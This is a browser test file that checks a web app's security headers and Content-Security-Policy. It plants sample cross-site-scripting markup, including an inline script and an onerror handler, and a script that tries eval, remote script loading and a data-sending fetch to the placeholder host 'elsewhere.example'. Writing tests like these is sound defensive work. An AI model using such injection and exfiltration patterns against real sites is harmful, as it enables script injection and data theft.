import type { Page } from '@playwright/test'

import { eachScreen } from './helpers/screens'
import { expect, test } from './helpers/test'

// The headers that the web server sends with every answer, and what they keep out. Every browser test already fails when
// the policy refuses something of the app's own (helpers/test.ts). These prove that there is a policy, and that it refuses
// what an attacker would bring. The preview server sends the headers of the web image, so what holds here holds there; with
// E2E_BASE_URL the same tests ask the image itself or a released address. How long HTTPS is kept, check-live.mjs looks at.

const NAMES = [
  'content-security-policy',
  'cross-origin-opener-policy',
  'cross-origin-resource-policy',
  'permissions-policy',
  'referrer-policy',
  'x-content-type-options',
  'x-frame-options',
]
const securityOf = (headers: Record<string, string>) => NAMES.map((name) => `${name}: ${headers[name] ?? 'not sent'}`)

/** Opens the app's first page and gives its headers. */
async function open(page: Page): Promise<Record<string, string>> {
  const headers = (await page.goto('/'))?.headers() ?? {}
  const hint =
    'This server sends no policy. vite.config.ts needs the plugin webImage(), a web server the headers of the image'
  expect(headers['content-security-policy'], hint).toBeDefined()
  return headers
}

/** Serves the app's page as if somebody had got `markup` into it. Everything else of the answer stays, its headers too. */
const plant = (page: Page, markup: string) =>
  page.route(
    ({ pathname }) => pathname === '/',
    async (route) => {
      const response = await route.fetch()
      const body = (await response.text()).replace('</body>', `${markup}</body>`)
      const { 'content-length': _length, 'content-encoding': _encoding, ...headers } = response.headers()
      await route.fulfill({ status: response.status(), headers, body })
    },
  )

/** What a planted script has left behind, if it ran. */
const mark = (page: Page) => page.evaluate(() => document.documentElement.dataset.planted ?? 'nothing')

test.describe('every answer has the headers', () => {
  eachScreen(({ name, path }) =>
    test(`${name}, opened by its address`, async ({ page }) => {
      const wanted = securityOf(await open(page))
      expect(securityOf((await page.request.get(path)).headers())).toEqual(wanted)
    }),
  )

  test("the app's script, and a file that is not there", async ({ page }) => {
    const wanted = securityOf(await open(page))
    const script = await page.locator('script[type="module"][src]').first().getAttribute('src')
    for (const path of [script ?? '', '/assets/not-there.js'])
      expect(securityOf((await page.request.get(path)).headers()), path).toEqual(wanted)
  })
})

test('the policy names what it lets in, and nothing that stands for everything', async ({ page }) => {
  const headers = await open(page)
  const policy = new Map(
    (headers['content-security-policy'] ?? '').split(';').map((part) => {
      const [name = '', ...sources] = part.trim().split(/\s+/)
      return [name, sources]
    }),
  )
  for (const name of ['default-src', 'object-src', 'base-uri']) expect(policy.get(name), name).toEqual(["'none'"])
  expect(policy.get('form-action')).toEqual(["'self'"])
  expect(policy.get('script-src')).toContain("'self'")
  for (const source of ["'unsafe-inline'", 'data:', 'blob:']) expect(policy.get('script-src')).not.toContain(source)
  for (const [name, sources] of policy)
    for (const source of ['*', 'http:', 'https:', "'unsafe-eval'"]) expect(sources, name).not.toContain(source)

  // 'self' and SAMEORIGIN only for a sign-in that is renewed in a hidden frame.
  expect([["'none'"], ["'self'"]]).toContainEqual(policy.get('frame-ancestors'))
  expect(headers['x-frame-options']).toMatch(/^(DENY|SAMEORIGIN)$/)
  expect(headers['x-content-type-options']).toBe('nosniff')
})

test('a script that somebody got into the page does not run', async ({ page, faults }) => {
  const write = `document.documentElement.dataset.planted = 'ran'`
  await plant(page, `<script>${write}</script><img src="/not-there.png" alt="" onerror="${write}">`)
  await open(page)
  await faults.expected(/^script-src-elem refused inline/)
  await faults.expected(/^script-src-attr refused inline/)
  expect(await mark(page)).toBe('nothing')
})

test('nor can a script turn text into code, load one from elsewhere or send data there', async ({ page, faults }) => {
  const reached: string[] = []
  await page.route(/^https:\/\/elsewhere\.example\//, (route) => {
    reached.push(route.request().url())
    return route.abort()
  })
  // From the app's own address, so the policy lets it load. It tries what an attacker would.
  await page.route('**/planted.js', (route) =>
    route.fulfill({
      contentType: 'text/javascript',
      body: `
        try { eval("document.documentElement.dataset.planted = 'eval ran'") } catch {}
        const script = document.createElement('script')
        script.src = 'https://elsewhere.example/planted.js'
        document.head.append(script)
        fetch('https://elsewhere.example/collect', { method: 'POST', body: 'x' }).catch(() => {})`,
    }),
  )
  await plant(page, '<script src="/planted.js"></script>')
  await open(page)
  await faults.expected(/^script-src refused eval/)
  // WebKit gives the port with an address.
  await faults.expected(/^script-src-elem refused https:\/\/elsewhere\.example(:443)?\/planted\.js/)
  await faults.expected(/^connect-src refused https:\/\/elsewhere\.example(:443)?\/collect/)
  expect(await mark(page)).toBe('nothing')
  expect(reached).toEqual([])
})

test('another site cannot show the app in a frame of its own', async ({ page, baseURL }) => {
  // Each browser refuses in its own way. What they share is that the framed page starts none of its scripts.
  const scripts: string[] = []
  page.on('request', (request) => {
    if (request.resourceType() === 'script') scripts.push(request.url())
  })
  await open(page)
  expect(scripts, 'opened by itself, the app starts its scripts').not.toEqual([])

  await page.goto('about:blank')
  scripts.length = 0
  await page.setContent(`<iframe src="${baseURL ?? ''}/" title="The app"></iframe>`)
  expect(scripts).toEqual([])
})
